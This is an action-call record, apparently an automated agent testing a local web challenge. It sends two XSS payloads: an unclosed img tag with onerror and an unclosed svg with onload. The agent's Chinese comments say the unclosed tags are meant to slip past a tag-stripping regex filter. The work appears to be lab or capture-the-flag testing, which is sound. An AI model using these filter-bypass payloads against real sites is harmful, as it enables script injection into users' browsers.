# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"expectations":"未闭合 img 标签保留回显，由后续 \u003c/form\u003e 的 \u003e 闭合，触发 onerror","identifier":"payload_unclosed_img","params":{"form":{"solution":"\u003cimg src=x onerror=alert('XSS')"},"method":"POST","timeout":30,"url":"http://127.0.0.1:32918/page"},"reason":"利用未闭合标签绕过 \u003c[^\u003e]*\u003e 过滤","tool_name":"do_http_request"},{"expectations":"未闭合 svg 标签保留回显","identifier":"payload_unclosed_svg","params":{"form":{"solution":"\u003csvg onload=alert('XSS')"},"method":"POST","timeout":30,"url":"http://127.0.0.1:32918/page"},"reason":"第二组对照：未闭合 svg onload","tool_name":"do_http_request"}],"identifier":"probe_unclosed_tag_bypass"}
```

